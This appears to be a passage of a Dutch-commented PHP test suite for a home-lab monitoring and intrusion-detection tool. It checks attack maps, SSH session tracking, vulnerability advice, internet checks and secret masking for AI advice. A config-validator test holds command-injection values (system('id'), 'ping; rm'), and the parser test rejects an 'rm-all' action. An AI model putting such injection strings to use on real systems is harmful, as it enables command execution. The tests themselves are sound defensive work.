    'aanvalskaart: poort, dienst en richting uit SSH, honeypot, Suricata (in en uit), uitgaand en weblogs');
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-map-a', '10.9.0.1', 'agent'), ('ci-map-b', '10.9.0.2', 'agent')");
$ma = (int) q("SELECT id FROM hosts WHERE name = 'ci-map-a'")->fetchColumn();
$mb = (int) q("SELECT id FROM hosts WHERE name = 'ci-map-b'")->fetchColumn();
// Oude incidenten zonder poort (dir NULL): worden bij het lezen afgeleid
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail, ip, cc, hits) VALUES
   (?, 1, 'bruteforce', '203.0.113.7', 'Brute force op SSH vanaf 203.0.113.7', '', '203.0.113.7', 'RU', 40),
   (?, 1, 'bruteforce', '203.0.113.7', 'Brute force op SSH vanaf 203.0.113.7', '', '203.0.113.7', 'RU', 8),
   (?, 2, 'out_bad', 'xmrig|198.51.100.9', 'Uitgaande verbinding naar een bekende aanvaller: xmrig → 198.51.100.9', 'Poort 4444, lijst: x', '198.51.100.9', 'BR', 12),
   (?, 1, 'chain', 'k', 'Keten', '', '203.0.113.7', 'RU', 1)", [$ma, $mb, $mb, $ma]);
q("INSERT INTO ids_blocks (host_id, ip, reason) VALUES (?, '203.0.113.7', 'ci')", [$ma]);
$fl = Ids::flows(['days' => 1]);
$ru = array_values(array_filter($fl['sources'], fn($x) => $x['ip'] === '203.0.113.7'))[0] ?? null;
$out = array_values(array_filter($fl['lines'], fn($x) => $x['ip'] === '198.51.100.9'))[0] ?? null;
$ruc = array_values(array_filter($fl['countries'], fn($x) => $x['cc'] === 'RU'))[0] ?? null;
ok($ru && $ru['hits'] === 48 && $ru['ntargets'] === 2 && $ru['blocked'] && $ru['blocked_on'] === ['ci-map-a'] && $out && $out['dir'] === 'o' && $out['port'] === 4444
    && $out['sev'] === 2 && $ruc && $ruc['hits'] === 48 && $fl['kpi']['multi'] >= 1,
    'aanvalskaart: pogingen per bron opgeteld, 2 doelwitten, blokkade per server, uitgaand apart, ketens tellen niet dubbel');
$fo2 = Ids::flows(['days' => 1, 'dir' => 'o']);
ok(!array_filter($fo2['lines'], fn($x) => $x['dir'] !== 'o') && count($fo2['lines']) >= 1, 'aanvalskaart: filter op richting');
q("DELETE FROM hosts WHERE name IN ('ci-map-a', 'ci-map-b')");

// 1.152.0 (agent 1.74.0): SSH-pogingen en sessies, Attack Flow (waargenomen of afgeleid) en de popup per IP
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-af-a', '10.8.0.1', 'agent'), ('ci-af-b', '10.8.0.2', 'agent')");
$fa = (int) q("SELECT id FROM hosts WHERE name = 'ci-af-a'")->fetchColumn();
$fb = (int) q("SELECT id FROM hosts WHERE name = 'ci-af-b'")->fetchColumn();
$hA = q('SELECT * FROM hosts WHERE id = ?', [$fa])->fetch();
$t0 = time() - 600;
$nst = SshEvents::store($hA, ['events' => [
        ['t' => $t0 + 60, 'k' => 'ssh', 'u' => 'rehman', 'ip' => '10.8.0.9', 'm' => 'publickey', 'p' => 51544],
        ['t' => $t0 + 960, 'k' => 'ssh_end', 'u' => 'rehman', 'ip' => '10.8.0.9', 'p' => 51544],   // (in de toekomst: wordt nu)
        ['t' => $t0, 'k' => 'sudo', 'u' => 'x']],
    'tries' => [['t' => $t0, 'ip' => '198.51.100.23', 'u' => 'root', 'p' => 50001], ['t' => $t0 + 1, 'ip' => '198.51.100.23', 'u' => 'admin', 'p' => 50002],
        ['t' => $t0 + 2, 'ip' => 'geen-ip', 'u' => 'x']]]);
$ses = array_values(array_filter(SshEvents::sessions(1), fn($x) => $x['host_id'] === $fa));
ok($nst === 4 && count($ses) === 1 && $ses[0]['user'] === 'rehman' && $ses[0]['port'] === 51544 && $ses[0]['method'] === 'publickey' && $ses[0]['closed_at'] !== null && $ses[0]['secs'] > 0
    && (int) q("SELECT COUNT(*) FROM ssh_events WHERE host_id = ? AND ok = 0", [$fa])->fetchColumn() === 2,
    'SSH: login met bronpoort, einde van de sessie gekoppeld (duur), losse mislukte pogingen; ongeldig IP en sudo overgeslagen');
// Attack Flow: extern → ci-af-a (SSH, waargenomen, geblokkeerd), daarna ci-af-a (10.8.0.1) → ci-af-b (keten: afgeleid)
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail, ip, cc, hits, created_at, last_seen) VALUES
   (?, 1, 'bruteforce', '198.51.100.23', 'Brute force op SSH vanaf 198.51.100.23', '', '198.51.100.23', 'RU', 12, NOW() - INTERVAL 30 MINUTE, NOW() - INTERVAL 20 MINUTE),
   (?, 2, 'chain', 'lateral|10.8.0.1', 'Keten: laterale beweging vanaf ci-af-a', '', '10.8.0.1', NULL, 1, NOW() - INTERVAL 10 MINUTE, NOW() - INTERVAL 10 MINUTE)", [$fa, $fb]);
q("INSERT INTO ids_blocks (host_id, ip, reason, created_at) VALUES (?, '198.51.100.23', 'ci', NOW() - INTERVAL 25 MINUTE)", [$fa]);
q("DELETE FROM ids_incidents WHERE type = 'chain' AND host_id = ?", [$fb]);   // ketens tellen niet mee op de kaart (Ids::flows): nu als gewone afgeleide melding
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail, ip, hits, created_at, last_seen) VALUES
   (?, 2, 'ti_ip', '10.8.0.1', 'Verbinding met een bekende aanvaller: 10.8.0.1', '', '10.8.0.1', 1, NOW() - INTERVAL 10 MINUTE, NOW() - INTERVAL 10 MINUTE)", [$fb]);
$af = AttackFlow::build(['days' => 1]);
$lExt = array_values(array_filter($af['lines'], fn($l) => $l['ip'] === '198.51.100.23' && $l['host_id'] === $fa))[0] ?? null;
$lInt = array_values(array_filter($af['lines'], fn($l) => $l['ip'] === '10.8.0.1'))[0] ?? null;
$sInt = array_values(array_filter($af['sources'], fn($x) => $x['ip'] === '10.8.0.1'))[0] ?? null;
$piv = array_values(array_filter($af['pivots'], fn($x) => $x['ip'] === '10.8.0.1'));
$tries = array_filter($af['events'], fn($e) => $e['ip'] === '198.51.100.23' && $e['k'] === 'try');
ok($lExt && $lExt['obs'] && $lExt['via'] === 'auth.log' && $lExt['outcome']['k'] === 'blocked' && $lInt && !$lInt['obs'] && $lInt['outcome']['k'] === 'unconfirmed'
    && $sInt && ($sInt['host']['id'] ?? 0) === $fa && $piv && !$piv[0]['obs'] && count($tries) === 2
    && array_filter($af['events'], fn($e) => $e['ip'] === '198.51.100.23' && $e['k'] === 'block'),
    'Attack Flow: SSH-aanval waargenomen (auth.log) en geblokkeerd; eigen server als bron herkend en als afgeleid getoond; losse pogingen en blokkade in de tijdlijn');
// 1.153.0: live: grootste aanvaller nu (pogingen van de laatste 15 minuten), wat het IDS deed, acties van het laatste uur, top 10
$lv = AttackFlow::build(['days' => 1, 'mins' => 60, 'host' => $fa])['live'];
$lv15 = AttackFlow::build(['days' => 1, 'mins' => 15, 'host' => $fa]);
ok(($lv['top']['ip'] ?? '') === '198.51.100.23' && $lv['top']['now'] && $lv['top']['per_min'] > 0 && count($lv['top']['spark']) === 15
    && in_array('ci-af-a', array_column($lv['top']['blocks'], 'host'), true) && $lv['busy']['active'] >= 1 && $lv['actions']['blocks'] >= 1
    && in_array('198.51.100.23', array_column($lv['top10'], 'ip'), true) && !in_array($fa, $lv['hit'], true)
    && !array_filter($lv15['lines'], fn($l) => $l['ip'] === '198.51.100.23') && $lv15['mins'] === 15 && in_array($lv['motion'], [0, 1, 2], true),
    'live: grootste aanvaller nu met pogingen per minuut en waar geblokkeerd, IDS-acties, top 10; geblokkeerd = server niet "nu geraakt"; venster van 15 minuten');
// 1.172.0: de stroom toont eerst wie nu (15 min) aanvalt en vult aan uit de top van 24 uur (gedimd); isolatie met reden in de banner
$fla = AttackFlow::build(['days' => 1, 'mins' => 15, 'host' => $fa])['flow'] ?? null;   // per server: andere tests maken ook live aanvallen
$flb = AttackFlow::build(['days' => 1, 'mins' => 15, 'host' => $fb])['flow'] ?? null;
$fs = $fla && $flb ? array_column($fla['sources'], 'live', 'ip') + array_column($flb['sources'], 'live', 'ip') : [];
$liveCol = $fla ? array_column($fla['sources'], 'live') : [];
ok($fla && $flb && ($fs['10.8.0.1'] ?? null) === true && ($fs['198.51.100.23'] ?? null) === false && count($fla['sources']) <= 10 && $flb['nlive'] >= 1
    && $liveCol === array_values(array_merge(array_filter($liveCol), array_filter($liveCol, fn($x) => !$x))) && $fla['days'] === 1,
    'Attack Flow: live aanvallers eerst, aangevuld tot tien met de grootste van de laatste 24 uur (die gemarkeerd als niet live)');
Ids::isolate($fb, 2, 'ci', '', 'ci-reden');
$iso = array_values(array_filter(Ids::isolated(), fn($x) => $x['id'] === $fb))[0] ?? null;
Ids::unisolate($fb, 'ci');
ok($iso && $iso['reason'] === 'ci-reden' && $iso['at'] && strtotime((string) $iso['until']) > time() && !array_filter(Ids::isolated(), fn($x) => $x['id'] === $fb),
    'isolatie: reden en starttijd voor de banner; na opheffen niet meer in de lijst');
// 1.154.0: Command center: SSH-logins (nieuw IP), mislukte pogingen, sudo, de toppers en de monitoring (uitgevoerd, fout, meldingen)
q("INSERT INTO access_log (host_id, kind, type, title, message, detail, created_at) VALUES
   (?, 'auth', 'ssh', 'x', 'x', '{\"type\":\"ssh\",\"user\":\"ci-cc\",\"ip\":\"203.0.113.77\",\"m\":\"publickey\"}', NOW() - INTERVAL 1 MINUTE),
   (?, 'authfail', 'ssh', 'x', 'x', '{\"type\":\"ssh\",\"users\":[\"root\"],\"ip\":\"198.51.100.23\",\"n\":7}', NOW() - INTERVAL 1 MINUTE),
   (?, 'auth', 'sudo', 'x', 'x', '{\"type\":\"sudo\",\"user\":\"ci-cc\",\"as\":\"root\",\"cmd\":\"-i\"}', NOW() - INTERVAL 1 MINUTE)", [$fa, $fa, $fa]);
$cck = (int) q('SELECT id FROM checks ORDER BY id LIMIT 1')->fetchColumn();
q("INSERT INTO results_hourly (check_id, hour, n, n_warn, n_crit) VALUES (?, DATE_FORMAT(NOW() - INTERVAL 1 HOUR, '%Y-%m-%d %H:00:00'), 60, 5, 2)
   ON DUPLICATE KEY UPDATE n = n + 60, n_warn = n_warn + 5, n_crit = n_crit + 2", [$cck]);
q("INSERT INTO alerts (check_id, status, title, message, sent_ok, created_at) VALUES (?, 2, 'ci', 'ci', 1, NOW() - INTERVAL 1 MINUTE)", [$cck]);
$cc = CommandCenter::data('7d', date('Y-m-d H:i:s', time() - 3600));
$lg = array_values(array_filter($cc['logins'], fn($x) => $x['user'] === 'ci-cc' && $x['type'] === 'ssh'));
ok($cc['sec']['ssh_login']['n'] >= 1 && $cc['sec']['ssh_login']['new_ips'] >= 1 && $cc['sec']['ssh_fail']['n'] >= 7 && $cc['sec']['sudo']['n'] >= 1
    && $lg && $lg[0]['new'] && $lg[0]['ip'] === '203.0.113.77' && ($cc['top']['ssh_block']['ip'] ?? '') !== '' && $cc['mon']['runs']['n'] >= 60
    && $cc['mon']['fails']['n'] >= 5 && in_array($cck, array_column($cc['mon']['most_failed'], 'id'), true) && in_array($cck, array_column($cc['mon']['fired'], 'id'), true)
    && $cc['seen']['logins'] >= 1 && $cc['seen']['crit'] >= 1 && CommandCenter::data('nonsense')['period'] === 'today',
    'Command center: SSH-logins met nieuw IP, mislukte pogingen, sudo, top-blokkade, checks uitgevoerd en fout, meldingen per check, sinds je laatste bezoek');
// 1.155.0: Analyse en advies: open poort → pakket → CVE (KEV) → advies met melding; banner van een apparaat zonder agent; status en "opgelost"
q("UPDATE hosts SET mode = 'agent' WHERE id = ?", [$fa]);
q("INSERT INTO vuln_inventory (host_id, mgr, os_id, os_version, os_name, ecosystem, hash, packages, exposed, updated_at) VALUES (?, 'dpkg', 'debian', '10', 'Debian 10', 'Debian:10', 'x', '[]', '[[\"openssh-server\",22,\"tcp\"]]', NOW())
   ON DUPLICATE KEY UPDATE exposed = VALUES(exposed), os_id = VALUES(os_id), os_version = VALUES(os_version)", [$fa]);
q("INSERT INTO agent_data (host_id, metric, value, updated_at) VALUES (?, 'ports', '[{\"port\":22,\"addr\":\"0.0.0.0\",\"proc\":\"sshd\"}]', NOW()) ON DUPLICATE KEY UPDATE value = VALUES(value)", [$fa]);
q("INSERT INTO vuln_findings (host_id, package, version, source, vuln_id, cve, fixed_version, first_seen, notified) VALUES (?, 'openssh-server', '1:9.2p1-2', 'openssh', 'DEBIAN-CVE-2099-0001', 'CVE-2099-0001', '1:9.2p1-2+deb12u3', NOW(), 1)", [$fa]);
q("INSERT INTO vuln_cve (cve, severity, cvss, epss, kev, kev_added) VALUES ('CVE-2099-0001', 4, 9.8, 0.9, 1, CURDATE()) ON DUPLICATE KEY UPDATE kev = 1");
save_setting('net_scan', '1');
$vulnWas = (string) setting('vuln_enabled', '0');
save_setting('vuln_enabled', '1');
q("INSERT INTO net_devices (mac, ip, kind, status, ports, info, first_seen, last_seen) VALUES ('aa:bb:cc:00:11:22', '192.0.2.77', 'camera', 'known', '[22,80]',
   '{\"banners\":{\"22\":\"SSH-2.0-OpenSSH_7.4\"},\"http\":{\"port\":80,\"server\":\"Boa/0.94.14rc21\"}}', NOW(), NOW())");
$ins = Insights::compute();
$byKey = array_column($ins, null, 'key');
$vs = $byKey["vuln_service|$fa|openssh-server"] ?? null;
$bn = array_values(array_filter($ins, fn($x) => str_starts_with($x['key'], 'banner|aa:bb:cc:00:11:22')));
ok($vs && $vs['sev'] === 2 && $vs['crit'] && str_contains(implode(' ', $vs['why']), '1:9.2p1-2+deb12u3') && str_contains(implode(' ', $vs['why']), 'poort 22')
    && !isset($byKey['vuln_important|CVE-2099-0001']) && isset($byKey["eol|$fa"]) && count($bn) === 2,
    'analyse: kwetsbare dienst (poort → pakket → CVE met KEV, opgelost-in), niet nog eens als losse CVE; Debian 10 zonder ondersteuning; verouderde OpenSSH en Boa op een apparaat zonder agent');
Insights::forget();   // geen adviezen van een eerdere run (cache van 5 minuten)
$ins1 = Insights::page();
Insights::setStatus("eol|$fa", 'na', 'ci');
$ins2 = Insights::page();
q("DELETE FROM vuln_findings WHERE cve = 'CVE-2099-0001'");
save_setting('insight_at', '0');
Insights::cron();
$res = (string) q('SELECT resolved_at FROM insight_state WHERE k = ?', ["vuln_service|$fa|openssh-server"])->fetchColumn();
$notified = (string) q('SELECT notified_at FROM insight_state WHERE k = ?', ["vuln_service|$fa|openssh-server"])->fetchColumn();
ok($ins2['domains']['vulns'] > $ins1['domains']['vulns'] && $res !== '' && $ins1['score'] >= 0 && !Insights::setStatus('x', 'kapot', 'ci') && $notified === '',
    'analyse: "niet van toepassing" telt niet in de score; na de update is het advies opgelost; onbekende status geweigerd');
save_setting('net_scan', '0');
save_setting('vuln_enabled', $vulnWas);
$ie = AttackFlow::ipEvents('198.51.100.23', 1);
$kinds = array_count_values(array_column($ie['rows'], 'k'));
ok(($kinds['fail'] ?? 0) === 2 && ($kinds['block'] ?? 0) === 1 && ($kinds['inc'] ?? 0) === 1 && $ie['counts']['fails'] === 2 && count($ie['blocks']) === 1
    && $ie['blocks'][0]['host'] === 'ci-af-a' && in_array('ci-af-b', $ie['not_blocked_on'], true) && $ie['explain'] !== null && $ie['incidents'][0]['observed'],
    'popup per IP: elke poging, de blokkade, de melding, waar het geblokkeerd is en waar nog niet, met de uitleg');
q("DELETE FROM hosts WHERE name IN ('ci-af-a', 'ci-af-b')");

section('Internet (1.157.0)');
$ck = ['warn_threshold' => 50, 'crit_threshold' => 150];
$pr = Internet::parsePing("64 bytes from 1.1.1.1: icmp_seq=1 ttl=57 time=4.10 ms\n64 bytes from 1.1.1.1: icmp_seq=2 ttl=57 time=5.10 ms\n5 packets transmitted, 2 received, 60% packet loss");
ok(abs($pr['avg'] - 4.6) < .01 && abs($pr['jitter'] - 1.0) < .01 && $pr['loss'] == 60.0 && $pr['sent'] === 5, 'ping lezen: gemiddelde, jitter en verlies');
$good = ['times' => [4, 5], 'avg' => 4.5, 'loss' => 0.0, 'jitter' => 1.0, 'sent' => 5];
$dead = ['times' => [], 'avg' => null, 'loss' => 100.0, 'jitter' => 0.0, 'sent' => 5];
$r1 = Internet::pingResult($ck, ['1.1.1.1' => $good, '8.8.8.8' => $good, '192.168.1.1' => ['avg' => .4] + $good], '192.168.1.1');
$r2 = Internet::pingResult($ck, ['1.1.1.1' => $dead, '8.8.8.8' => $dead, '192.168.1.1' => ['avg' => .4] + $good], '192.168.1.1');
$r3 = Internet::pingResult($ck, ['1.1.1.1' => $dead, '8.8.8.8' => $dead, '192.168.1.1' => $dead], '192.168.1.1');
$r4 = Internet::pingResult($ck, ['1.1.1.1' => $good, '8.8.8.8' => $dead], null);
ok($r1['status'] === STATUS_OK && $r1['value'] == 4.5 && str_contains($r1['message'], 'router'), 'internet ping: OK met de router erbij');
ok($r2['status'] === STATUS_CRIT && str_contains($r2['message'], 'antwoordt wel') && $r3['status'] === STATUS_CRIT && str_contains($r3['message'], 'eigen netwerk'),
    'geen internet: router wel of niet bereikbaar maakt verschil in de melding');
ok($r4['status'] === STATUS_WARN, 'één van de twee adressen weg = warning');
$rr = Internet::respResult(['warn_threshold' => 500, 'crit_threshold' => 2000], ['https://www.google.com/generate_204' => ['dns' => 10, 'conn' => 20, 'tls' => 40, 'ttfb' => 60],
    'https://www.cloudflare.com/cdn-cgi/trace' => ['error' => 'timeout']]);
ok($rr['status'] === STATUS_WARN && $rr['value'] == 60.0 && str_contains($rr['message'], 'google.com'), 'responstijd: één site weg = warning, gemiddelde van de rest');
ok(Internet::times('9:30, 03:30 25:00 13.30 9:30') === ['03:30', '09:30', '13:30'] && Internet::cleanTimes('x') === Internet::TIMES, 'tijden van de snelheidstest netjes gemaakt');
ok(Smart::eligible(['type' => 'internet', 'metric' => 'ping']) && !Smart::eligible(['type' => 'internet', 'metric' => 'down']), 'internet: ping leert mee, snelheid niet');
// Eén klik: apparaat met vier checks; nog een keer = niets dubbel
$ih = Internet::install();
Internet::install();
ok((int) q("SELECT COUNT(*) FROM checks WHERE host_id = ? AND type = 'internet'", [$ih])->fetchColumn() === 4, 'Internet toevoegen: één apparaat met vier checks');
$down = q("SELECT * FROM checks WHERE host_id = ? AND metric = 'down'", [$ih])->fetch();
ok(Internet::run($down)['status'] === STATUS_UNKNOWN && Internet::due(), 'nog geen snelheidstest: onbekend, en meteen aan de beurt');
// Snelheidstest tegen een nep-testserver
$port = 18000 + random_int(0, 999);
$srv = proc_open(['env', 'PHP_CLI_SERVER_WORKERS=4', PHP_BINARY, '-S', "127.0.0.1:$port", __DIR__ . '/fake-speed.php'], [1 => ['file', '/dev/null', 'w'], 2 => ['file', '/dev/null', 'w']], $pp);
for ($i = 0; $i < 50 && !@fsockopen('127.0.0.1', $port); $i++) {
    usleep(100000);
}
save_setting('inet_speed_url', "http://127.0.0.1:$port");
save_setting('inet_speed_mb', '20');
$sp = Internet::speedtest();
ok($sp['err'] === null && $sp['down'] > 1 && $sp['up'] > 1 && $sp['colo'] === 'AMS' && $sp['mb_down'] >= 20, 'snelheidstest: download, upload, locatie (' . json_encode($sp) . ')');
save_setting('inet_down', '100000');
save_setting('inet_warn_pct', '70');
save_setting('inet_crit_pct', '40');
$rd = Internet::run($down);
ok($rd['value'] == $sp['down'] && str_contains($rd['message'], 'van 100000') && ($rd['status'] === STATUS_CRIT || $sp['down'] >= 40000), 'download vergeleken met het abonnement');
ok(!Internet::due(), 'na de test: niet meteen nog een');
save_setting('inet_speed_url', 'http://127.0.0.1:1');
$bad = Internet::speedtest();
ok($bad['err'] !== null && Internet::run($down)['status'] === STATUS_UNKNOWN, 'testserver weg: test mislukt, check onbekend met de reden');
proc_terminate($srv);
proc_close($srv);
q('DELETE FROM hosts WHERE id = ?', [$ih]);
q('DELETE FROM inet_speed');
save_setting('inet_speed_url', 'https://speed.cloudflare.com');
save_setting('inet_down', '1000');

section('Grote instellingen (1.157.4)');
$big = json_encode(array_map(static fn($i) => "homeassistant/sensor/rzmon_check_$i/config", range(1, 4000)));
save_setting('mqtt_topics', $big);
ok(strlen($big) > 65535 && q("SELECT value FROM settings WHERE name = 'mqtt_topics'")->fetchColumn() === $big, 'een lijst MQTT-topics groter dan 64 KB wordt bewaard (' . round(strlen($big) / 1024) . ' KB)');
save_setting('mqtt_topics', '[]');

section('config.php via de hulpdienst (1.168.0)');
$refused = 0;
foreach ([['evil' => 'x'], ['base_url' => "http://x'.system('id').'"], ['ping_bin' => 'ping; rm'], ['db' => ['host' => 'a;b', 'name' => 'x', 'user' => 'y']],
          ['php' => ['memory_limit' => '1G; x']], ['timezone' => 'Mars/Olympus']] as $bad) {
    try { Installer::cleanConfigChanges($bad); } catch (InvalidArgumentException $e) { $refused++; }
}
ok($refused === 6, 'onbekende velden en vreemde waarden worden geweigerd (' . $refused . '/6)');
$okc = Installer::cleanConfigChanges(['timezone' => 'Europe/Brussels', 'base_url' => 'http://192.168.2.207', 'php' => ['memory_limit' => '256M', 'max_execution_time' => '', 'display_errors' => '0'],
    'db' => ['host' => '127.0.0.1', 'port' => '3306', 'name' => 'rzmon', 'user' => 'rzmon', 'pass' => "a'b\"c\\d"]]);
$tmpCfg = tempnam(sys_get_temp_dir(), 'rzcfg');
file_put_contents($tmpCfg, Installer::renderConfig($okc));
$back = include $tmpCfg;
unlink($tmpCfg);
ok($okc['db']['port'] === 3306 && $okc['db']['pass'] === "a'b\"c\\d" && ($back['db']['pass'] ?? null) === "a'b\"c\\d",
    'geldige waarden blijven, een wachtwoord met aanhalingstekens komt ongeschonden in config.php');

section('Beschikbaarheid per groep (1.169.0)');
ok(Availability::allDown([[0, 10, false], [5, 20, true]], 2) === [[5, 10, false]], 'een storing telt pas als alle bereikbaarheidschecks tegelijk CRITICAL zijn');
ok(Availability::allDown([[0, 10, false], [5, 20, true]], 1) === [[0, 20, true]], 'met één check per keer: overlappende stukken worden één storing die nog bezig is');
q("INSERT INTO hosts (name, address, mode, grp) VALUES ('av-test', '192.0.2.9', 'remote', 'Thuis')");
$avH = (int) db()->lastInsertId();
q("INSERT INTO checks (host_id, type, name, status) VALUES (?, 'ping', 'Ping', 0)", [$avH]);
$avC = (int) db()->lastInsertId();
for ($i = 1; $i <= 10; $i++) {
    q('INSERT INTO results (check_id, status, created_at) VALUES (?, ?, NOW() - INTERVAL ? MINUTE)', [$avC, $i <= 2 ? 2 : 0, $i * 60 + 30]);
}
q('INSERT INTO status_changes (check_id, from_status, to_status, created_at) VALUES (?, 0, 2, NOW() - INTERVAL 3 HOUR), (?, 2, 0, NOW() - INTERVAL 2 HOUR)', [$avC, $avC]);
$av = Availability::report(1)['hosts'][$avH] ?? null;
ok($av !== null && abs($av['pct'] - 80.0) < 0.01 && $av['n'] === 1 && abs($av['down_s'] - 3600) <= 2 && !$av['open'] && count($av['series']) === 24,
    '24 uur: 80% beschikbaar, één storing van een uur, 24 uurblokjes (' . json_encode($av ? [$av['pct'], $av['n'], $av['down_s']] : null) . ')');
q('INSERT INTO status_changes (check_id, from_status, to_status, created_at) VALUES (?, 0, 2, NOW() - INTERVAL 10 MINUTE)', [$avC]);
$av = Availability::report(7)['hosts'][$avH] ?? null;
ok($av !== null && $av['n'] === 2 && $av['open'] && count($av['series']) === 7, '7 dagen: een storing die nog bezig is telt mee, 7 dagblokjes');
q('DELETE FROM hosts WHERE id = ?', [$avH]);

section('Domein, MQTT en VPN (1.170.0)');
ok(NetChecks::domainName('https://www.Example.NL/pad') === 'example.nl' && NetChecks::domainName('mijn.domein.nl.') === 'mijn.domein.nl'
    && NetChecks::domainName('geen domein') === null && NetChecks::domainName('a.b') === null, 'domeinnaam uit een URL, met www en punt erachter; onzin geweigerd');
$rd = NetChecks::rdapParse(['status' => ['active', 'client transfer prohibited'], 'events' => [['eventAction' => 'registration', 'eventDate' => '2010-01-01T00:00:00Z'],
    ['eventAction' => 'expiration', 'eventDate' => gmdate('Y-m-d\TH:i:s\Z', time() + 20 * 86400 + 3600)]],
    'entities' => [['roles' => ['registrar'], 'vcardArray' => ['vcard', [['version', [], 'text', '4.0'], ['fn', [], 'text', 'Voorbeeld Registrar BV']]]]]]);
$dc = ['warn_threshold' => 30, 'crit_threshold' => 14];
$r = NetChecks::domainResult($dc, $rd + ['name' => 'example.nl']);
ok($r['status'] === STATUS_WARN && $r['value'] === 20.0 && str_contains($r['message'], 'Voorbeeld Registrar BV'), 'RDAP: verloopt over 20 dagen = WARNING (drempel 30), met de registrar');
$r = NetChecks::domainResult($dc, ['exp' => null, 'status' => ['active'], 'registrar' => '', 'name' => 'sidn.nl']);
ok($r['status'] === STATUS_OK && $r['value'] === null, 'zonder verloopdatum (zoals .nl): OK zolang de status actief is');
$r = NetChecks::domainResult($dc, ['exp' => time() + 300 * 86400, 'status' => ['pending delete'], 'registrar' => '', 'name' => 'x.com']);
ok($r['status'] === STATUS_CRIT, 'status pending delete = CRITICAL, ook als de verloopdatum ver weg is');
ok(NetChecks::domainResult($dc, ['missing' => true, 'name' => 'weg.com'])['status'] === STATUS_CRIT, 'domein niet gevonden bij de registry = CRITICAL');
ok(NetChecks::gluetunResult('running', ['public_ip' => '185.65.134.1', 'country' => 'Netherlands'], '84.1.2.3', '')['status'] === STATUS_OK
    && NetChecks::gluetunResult('running', ['public_ip' => '84.1.2.3'], '84.1.2.3', '')['status'] === STATUS_CRIT
    && NetChecks::gluetunResult('stopped', [], null, '')['status'] === STATUS_CRIT
    && NetChecks::gluetunResult('running', ['public_ip' => '185.65.134.1', 'country' => 'Netherlands'], null, 'Belgium')['status'] === STATUS_WARN,
    'Gluetun: draait = OK, eigen IP = lek (CRITICAL), gestopt = CRITICAL, ander land = WARNING');
$wc = ['target' => '', 'warn_threshold' => 300, 'crit_threshold' => 900];
$peers = [['id' => 'wg0:AbCd', 'iface' => 'wg0', 'peer' => 'AbCd', 'hs' => 70, 'rx' => 1000, 'tx' => 2000], ['id' => 'wg0:XyZ', 'iface' => 'wg0', 'peer' => 'XyZ', 'hs' => 1200]];
$r = NetChecks::wgResult($wc, $peers);
ok($r['status'] === STATUS_CRIT && $r['value'] === 1200.0, 'WireGuard: de oudste handshake telt (20 min = CRITICAL)');
ok(NetChecks::wgResult(['target' => 'wg0:AbCd'] + $wc, $peers)['status'] === STATUS_OK, 'WireGuard: één peer gekozen, handshake 70 s geleden = OK');
ok(NetChecks::wgResult($wc, [['id' => 'wg1:Q', 'iface' => 'wg1', 'peer' => 'Q', 'hs' => -1]])['status'] === STATUS_CRIT, 'WireGuard: nog nooit een handshake = CRITICAL');
ok(NetChecks::wgResult(['target' => 'wg9'] + $wc, $peers)['status'] === STATUS_UNKNOWN, 'WireGuard: onbekende interface = onbekend');
$mq = NetChecks::run(['id' => 0, 'type' => 'mqtt', 'target' => '127.0.0.1:1', 'options' => '{}', 'warn_threshold' => 500, 'crit_threshold' => 2000, 'metric' => null],
    ['id' => 0, 'address' => '127.0.0.1', 'mode' => 'remote']);
ok($mq['status'] === STATUS_CRIT && str_contains($mq['message'], '127.0.0.1:1'), 'MQTT: broker niet bereikbaar = CRITICAL met het adres');
ok(ExtraChecks::maskOptions('{"user":"rz","pass":"geheim"}') === '{"user":"rz","pass":"' . ExtraChecks::MASK . '"}', 'MQTT- en Gluetun-wachtwoord gaan gemaskeerd naar de browser');

section('AI-advies (1.171.0)');
[$m, $map] = Ai::mask("web01.thuis.lan (192.168.1.10) meldt: web01 down, mail beheer@voorbeeld.nl, fe80::1 en 2001:db8::5", ['web01.thuis.lan', 'web01']);
ok(!str_contains($m, 'web01') && !str_contains($m, '192.168.1.10') && !str_contains($m, 'beheer@') && !str_contains($m, '2001:db8::5') && str_contains($m, 'server-1'),
    'maskeren: servernamen, IPv4, IPv6 en e-mail worden labels (' . $m . ')');
ok(Ai::unmask('Herstart de dienst op server-2 en kijk naar ip-1.', $map) === 'Herstart de dienst op web01 en kijk naar 192.168.1.10.', 'labels in het antwoord worden weer de echte namen');
$sc = Ai::scrub("password=geheim123 token: abc\nAuthorization: Bearer eyJhbGciOiJIUzI1NiJ9.x\n-----BEGIN " . "PRIVATE KEY-----\nMIIE\n-----END " . "PRIVATE KEY-----\napi_key=\"sk-abcdefghijklmnopqrst\"");
ok(!preg_match('/geheim123|abc\b|eyJhbG|MIIE|sk-abcdef/', $sc), 'geheimen gaan eruit: wachtwoord, token, Bearer, privésleutel, API-sleutel');
[$txt, $act] = Ai::parseAction("### Oplossing\nHerstart.\nACTIE: restart", ['restart']);
[, $act2] = Ai::parseAction("Doe iets.\nACTIE: cmd:rm-all", ['restart']);
ok($act === 'restart' && !str_contains($txt, 'ACTIE') && $act2 === null, 'een voorgestelde actie telt alleen als hij in de lijst staat; de regel verdwijnt uit de tekst');
save_setting('ai_on', '0');
$off = false;
try { Ai::ask('check', 1, 'test'); } catch (RuntimeException $e) { $off = true; }
ok($off && Ai::stateInfo(['role' => 'admin']) === null && Ai::diagLines(1) === [], 'AI uit: niets vragen, niets in de status voor de browser, geen diagnose naar de agent');
save_setting('ai_on', '1');
save_setting('ai_provider', 'ollama');
save_setting('ai_ollama_model', 'test');
q("INSERT INTO hosts (name, address, mode) VALUES ('ai-host', '192.0.2.50', 'remote')");
$aiH = (int) db()->lastInsertId();
q("INSERT INTO checks (host_id, type, name, target, status, last_message, problem_since) VALUES (?, 'tcp', 'SSH', '22', 2, 'Poort 22 onbereikbaar', NOW())", [$aiH]);
$aiC = (int) db()->lastInsertId();
$ctx = Ai::context('check', $aiC);
ok(str_contains($ctx['text'], 'ai-host') && str_contains($ctx['text'], 'Poort 22 onbereikbaar') && ($ctx['diag']['via'] ?? '') === 'rzmon' && $ctx['actions'] === [],
    'context van een check: server, melding, netwerkdiagnose door RzSense (geen agent), geen herstelacties');
q('DELETE FROM hosts WHERE id = ?', [$aiH]);
save_setting('ai_on', '0');
